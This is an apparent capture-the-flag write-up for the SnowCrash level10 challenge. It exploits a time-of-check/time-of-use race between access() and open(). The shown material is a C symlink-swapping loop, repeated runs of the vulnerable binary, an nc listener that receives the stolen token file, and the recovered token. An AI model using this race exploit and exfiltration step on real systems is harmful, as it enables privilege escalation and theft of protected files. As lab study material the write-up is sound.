__
First we have another binary with a token file.
The binary will send a file to a host set as arguments if you have permission to it.
__
![[Pasted image 20240813072724.png]]
After analyzing with ghidra we see something interesting. The access and the open functions are far apart wich might give us our window to use the opened file after a permission check is made.
__
There are 2 import thing to keep in mind about access():
- `access() always dereferences symbolic links`
- `Using these calls to check if a user is authorized to, for example, open a file before actually doing so using open(2) creates a security hole, because the user might exploit the short time interval between checking and opening the file to manipulate it.`
__
Now we will create a small C program that will use the same symlink file to link the token and the path /dev/null wich we have access to
```
#include <unistd.h>
int main ()
{
        while(1)
        {
                unlink("/tmp/link");
                symlink("/dev/null", "/tmp/link");

                unlink("/tmp/link");
                symlink("/home/user/level10/token", "/tmp/link");

        }
        return 0;
}
```
We will run the binary as followed `exec /tmp/a.out &` so we send the process to background and run the `level10` binary on the link file multiple times. Also we will set up a nc listener on our host machine to connect to:
```
level10@SnowCrash:~$ ./level10 /tmp/link 192.168.118.128
You don't have access to /tmp/link
level10@SnowCrash:~$ ./level10 /tmp/link 192.168.118.128
You don't have access to /tmp/link
level10@SnowCrash:~$ ./level10 /tmp/link 192.168.118.128
You don't have access to /tmp/link
level10@SnowCrash:~$ ./level10 /tmp/link 192.168.118.128
Connecting to 192.168.118.128:6969 .. Connected!
Sending file .. wrote file!

┌──(kali㉿kali)-[~/42/SnowCrash/level10]
└─$ nc -lvnp 6969
listening on [any] 6969 ...
connect to [192.168.118.128] from (UNKNOWN) [192.168.118.148] 47364
.*( )*.
woupa2yuojeeaaed06riuj63c
```